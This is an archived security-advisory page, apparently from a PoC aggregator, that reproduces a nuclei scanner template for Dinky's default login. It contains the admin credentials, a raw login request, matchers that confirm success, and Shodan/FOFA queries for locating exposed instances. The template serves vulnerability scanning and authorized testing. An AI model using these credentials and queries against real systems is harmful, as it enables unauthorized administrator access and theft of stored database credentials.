---
title: 'dinky-default-login: Dinky - Default Login'
cve: ''
severity: 高危
type: ''
vendor: datalinkdc
product: dinky
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dinky/dinky-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Zdv67yp4N5-2sfZrPERrNdNQWAZY8mXPGdv2XVUSn1OQCZ5zCKaW5lWe9oCXq1aIqVsp9O29C9BP
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dinky/dinky-default-login.yaml
---

# dinky-default-login: Dinky - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Zdv67yp4N5-2sfZrPERrNdNQWAZY8mXPGdv2XVUSn1OQCZ5zCKaW5lWe9oCXq1aIqVsp9O29C9BP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dinky
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Dinky ships with the default administrator credentials admin/dinky123!@#. An attacker can log in to the real-time data development platform as super administrator and create or submit Flink SQL jobs, manage data sources and read stored database credentials.

## PoC

```yaml
id: dinky-default-login

info:
  name: Dinky - Default Login
  author: s4e-io
  severity: high
  description: |
    Dinky ships with the default administrator credentials admin/dinky123!@#. An attacker can log in to the real-time data development platform as super administrator and create or submit Flink SQL jobs, manage data sources and read stored database credentials.
  reference:
    - https://github.com/DataLinkDC/dinky/blob/v1.2.5/docs/docs/get_started/quick_experience.md
    - https://github.com/DataLinkDC/dinky/blob/v1.2.5/script/sql/dinky-mysql.sql
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    vendor: datalinkdc
    product: dinky
    shodan-query: http.title:"Dinky"
    fofa-query: title="Dinky"
  tags: dinky,datalinkdc,default-login,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>Dinky</title>")'
        condition: and
        internal: true

  - raw:
      - |
        POST /api/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","ldapLogin":false,"autoLogin":true}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - dinky123!@#

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"success\":true","\"code\":0","\"username\":\"admin\"")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4b0a00483046022100c6ef37228ec1b3323b42c7f13cdc42c812b5663bc457ae1b62500dae1bc78eda02210096749d64acabbdfb94c32ad4e5502f224bbbf05b83e7cbd2d6d935a5ab339ec5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_dinky-default-login-dinky-default-login.yaml`](../../pocs/2026/2026_dinky-default-login-dinky-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dinky/dinky-default-login.yaml
